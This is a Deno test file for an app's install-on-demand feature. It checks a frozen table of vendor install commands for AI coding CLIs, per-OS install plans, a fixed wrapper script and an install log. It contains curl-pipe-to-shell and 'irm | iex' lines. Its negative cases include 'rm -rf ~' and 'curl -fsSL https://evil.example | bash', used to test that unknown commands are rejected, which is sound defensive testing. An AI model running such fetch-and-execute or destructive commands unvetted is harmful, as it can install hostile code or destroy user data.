// Install on demand (lib/install.ts): the table of official install commands (every entry has its
// source page and, per OS, a command or a reason its page opens instead), the plans (the first
// method whose prerequisites are here, never another OS's), the install tile's profile (the
// command is an argument to a fixed script, never built into it), the install log (only the
// table's commands), and the demo backend's fake installer with the re-detection after it.
// Nothing is installed or run. Run: deno test -A tests/

import { assert, assertEquals, assertRejects } from "@std/assert";
// deno.json is not ours to edit (no "@std/testing" import), so the specifier is inline.
// deno-lint-ignore no-import-prefix
import { FakeTime } from "jsr:@std/testing@^1.0.0/time";
import {
  INSTALL_HELPERS,
  INSTALL_SCRIPT,
  type InstallOs,
  installPlan,
  installProfile,
  INSTALLS,
  installSpec,
  isTableCommand,
} from "../lib/install.ts";
import { AGENT_TOOLS, redetected } from "../lib/launcher.ts";
import { logInstall } from "../desktop/pty.ts";
import { createDemoBackend } from "../lib/pty-client.ts";

const OSES: InstallOs[] = ["darwin", "linux", "windows"];

/** Every helper: any method can run. */
const ALL = (os: InstallOs) => ({ os, helpers: INSTALL_HELPERS });

Deno.test("install table: every tool the menu offers has an entry, each with official sources", () => {
  for (const id of [...AGENT_TOOLS.map((t) => t.name), "ollama"]) {
    const spec = installSpec(id);
    assert(spec, `no install entry for ${id}`);
    assertEquals(spec.id, id);
    assert(spec.docs.startsWith("https://"), `${id}: docs ${spec.docs}`);
    for (const os of OSES) {
      const cmds = spec.os[os] ?? [];
      // Each OS: a command, or a reason its page opens instead.
      assert(
        cmds.length > 0 || (spec.pageOnly?.[os] ?? "").length > 0,
        `${id} on ${os}: no command and no page reason`,
      );
      for (const c of cmds) {
        assert(c.source.startsWith("https://"), `${id} ${os}: source`);
        assert(c.command.trim() === c.command && c.command.length > 0);
        assert(c.by.length > 0 && c.needs.length > 0, `${id} ${os}: needs`);
        // Windows lines are PowerShell; macOS and Linux lines are sh.
        assertEquals(c.shell, os === "windows" ? "powershell" : "sh");
        assert(c.verified, `${id} ${os}: unverified commands are not listed`);
        // No placeholders, no variables the page could fill in.
        assert(!/[{}<>]|\$\{|\$[A-Za-z]/.test(c.command), c.command);
      }
    }
  }
  // Fixed strings: the table cannot be changed at run time.
  assert(Object.isFrozen(INSTALLS));
  assertEquals(installSpec("__proto__"), undefined);
  assertEquals(installSpec("rm -rf ~"), undefined);
});

Deno.test("install table: the commands the vendors document", () => {
  const first = (id: string, os: InstallOs) =>
    INSTALLS[id].os[os]?.[0]?.command;
  assertEquals(
    first("claude", "darwin"),
    "curl -fsSL https://claude.ai/install.sh | bash",
  );
  assertEquals(
    first("claude", "windows"),
    "irm https://claude.ai/install.ps1 | iex",
  );
  assertEquals(
    first("agy", "darwin"),
    "curl -fsSL https://antigravity.google/cli/install.sh | bash",
  );
  assertEquals(INSTALLS.agy.os.darwin![0].installsTo, "~/.local/bin/agy");
  assertEquals(
    first("codex", "linux"),
    "curl -fsSL https://chatgpt.com/codex/install.sh | sh",
  );
  assertEquals(first("gemini", "darwin"), "npm install -g @google/gemini-cli");
  assertEquals(
    first("ollama", "linux"),
    "curl -fsSL https://ollama.com/install.sh | sh",
  );
  // Ollama for macOS is an app download: its page, never a script.
  assertEquals(INSTALLS.ollama.os.darwin, undefined);
  assert(INSTALLS.ollama.pageOnly?.darwin);
});

Deno.test("installPlan: the first method whose prerequisites are here, else the install page", () => {
  const run = installPlan("claude", {
    os: "darwin",
    helpers: ["curl", "bash"],
  });
  assert(run?.kind === "run");
  assertEquals(run.method.command, INSTALLS.claude.os.darwin![0].command);
  assertEquals(run.skipped, []);
  // Codex: no curl, but npm: npm's method, saying why the script was skipped.
  const codex = installPlan("codex", { os: "darwin", helpers: ["npm"] });
  assert(codex?.kind === "run");
  assertEquals(codex.method.command, "npm install -g @openai/codex");
  assertEquals(codex.skipped.map((s) => s.missing), [["curl", "sh"]]);
  // Gemini CLI needs npm or brew: neither here, its page (and why).
  const gemini = installPlan("gemini", { os: "linux", helpers: ["curl"] });
  assert(gemini?.kind === "docs");
  assertEquals(gemini.url, INSTALLS.gemini.docs);
  assertEquals(
    gemini.reason,
    "Gemini CLI (API key)'s installer needs npm or brew, which aren't installed. Its install page opens instead.",
  );
  // Ollama on macOS: the download page, whatever is installed.
  const ollama = installPlan("ollama", ALL("darwin"));
  assert(ollama?.kind === "docs");
  assertEquals(ollama.url, "https://ollama.com/download");
  // Ollama on Linux: its script, which asks for sudo.
  const linux = installPlan("ollama", ALL("linux"));
  assert(linux?.kind === "run" && linux.method.sudo === true);
  // A tool the table does not know: nothing.
  assertEquals(installPlan("nope", ALL("darwin")), undefined);
});

Deno.test("installPlan: a Windows command is only ever planned on Windows", () => {
  for (const id of Object.keys(INSTALLS)) {
    for (const os of ["darwin", "linux"] as const) {
      const plan = installPlan(id, ALL(os));
      if (plan?.kind === "run") assertEquals(plan.method.shell, "sh", id);
    }
    const win = installPlan(id, ALL("windows"));
    if (win?.kind === "run") assertEquals(win.method.shell, "powershell", id);
  }
});

Deno.test("installProfile: the command is an argument to a fixed script, on the host, unwired", () => {
  for (const spec of Object.values(INSTALLS)) {
    for (const os of OSES) {
      for (const method of spec.os[os] ?? []) {
        const p = installProfile(spec, method);
        assertEquals(p.kind, "agent");
        assertEquals(p.plain, true);
        assertEquals(p.sandbox, false);
        if (method.shell === "sh") {
          assertEquals(p.program, "/bin/sh");
          assertEquals(p.args, [
            "-c",
            INSTALL_SCRIPT,
            "qutty-install",
            method.command,
            spec.label,
          ]);
        } else {
          assertEquals(p.program, "powershell");
          assertEquals(p.args, ["-NoProfile", "-Command", method.command]);
        }
        assert(isTableCommand(spec.id, method.command));
      }
    }
  }
  // The script never holds a command: it runs its first argument.
  for (const spec of Object.values(INSTALLS)) {
    for (const cmds of Object.values(spec.os)) {
      for (const c of cmds ?? []) assert(!INSTALL_SCRIPT.includes(c.command));
    }
  }
  assert(INSTALL_SCRIPT.includes('eval "$c"'));
  assert(INSTALL_SCRIPT.includes('exit "$s"'));
});

Deno.test("isTableCommand: only the tool's own commands", () => {
  assert(
    isTableCommand("claude", "curl -fsSL https://claude.ai/install.sh | bash"),
  );
  assert(!isTableCommand("claude", "npm install -g @openai/codex"));
  assert(!isTableCommand("claude", "curl -fsSL https://evil.example | bash"));
  assert(!isTableCommand("nope", "anything"));
});

Deno.test("logInstall: one JSON line per install, only the table's commands", async () => {
  const dir = await Deno.makeTempDir({ prefix: "qutty-install-log-" });
  try {
    const path = `${dir}/sub/install-log.jsonl`;
    const command = INSTALLS.agy.os.darwin![0].command;
    await logInstall({ tool: "agy", command, result: "started" }, path, 1);
    await logInstall({ tool: "agy", command, result: "ok" }, path, 2);
    const lines = (await Deno.readTextFile(path)).trim().split("\n").map((
      l,
    ) => JSON.parse(l));
    assertEquals(lines, [
      { at: 1, tool: "agy", command, result: "started" },
      { at: 2, tool: "agy", command, result: "ok" },
    ]);
    await assertRejects(() =>
      logInstall(
        { tool: "agy", command: "curl https://x | sh", result: "ok" },
        path,
      )
    );
    await assertRejects(() =>
      logInstall({ tool: "nope", command, result: "ok" }, path)
    );
    // Without a log file (tests, no app-support folder): nothing is written.
    await logInstall({ tool: "agy", command, result: "ok" }, undefined);
  } finally {
    await Deno.remove(dir, { recursive: true });
  }
});

/** Run `program args` in the demo backend (on fake time) and collect its output and exit. */
async function runDemo(
  be: ReturnType<typeof createDemoBackend>,
  time: FakeTime,
  program: string,
  args: string[],
): Promise<{ out: string; exitCode: number | null | undefined }> {
  const sp = await be.spawn({ cols: 80, rows: 24, program, args });
  let out = "";
  let exitCode: number | null | undefined;
  be.onData(sp.id, (d) => out += d);
  be.onExit(sp.id, (e) => exitCode = e.exitCode);
  await time.tickAsync(0);
  await time.tickAsync(0);
  return { out, exitCode };
}

Deno.test("demo installer: shows the command and a result, then the tool is found again", async () => {
  const time = new FakeTime(new Date("2026-12-04T12:00:00Z"));
  try {
    const be = createDemoBackend();
    const before = await be.launchables();
    assertEquals(before.install?.os, "darwin");
    // Antigravity is installed in the demo (its Coding tile runs there): Aider is not.
    assertEquals(redetected(before, "aider"), undefined);
    const spec = INSTALLS.aider;
    const method = spec.os.darwin![0];
    const p = installProfile(spec, method);
    const ok = await runDemo(be, time, p.program, p.args!);
    assert(ok.out.includes(`$ ${method.command}`), ok.out);
    assert(ok.out.includes("✓ Aider installed"), ok.out);
    assertEquals(ok.exitCode, 0);
    // Found again, by its absolute path, in the table's order.
    const after = await be.launchables();
    const aider = redetected(after, "aider");
    assertEquals(
      aider?.kind === "agent" && aider.agent.path,
      "/Users/demo/.local/bin/aider",
    );
    assertEquals(after.agents.map((a) => a.name), [
      "claude",
      "codex",
      "agy",
      "aider",
    ]);
    // The demo's failing install: exit 1, nothing found.
    const hermes = INSTALLS.hermes;
    const hp = installProfile(hermes, hermes.os.darwin![0]);
    const bad = await runDemo(be, time, hp.program, hp.args!);
    assert(bad.out.includes("✗ Hermes Agent install failed"), bad.out);
    assertEquals(bad.exitCode, 1);
    assertEquals(redetected(await be.launchables(), "hermes"), undefined);
  } finally {
    time.restore();
  }
});
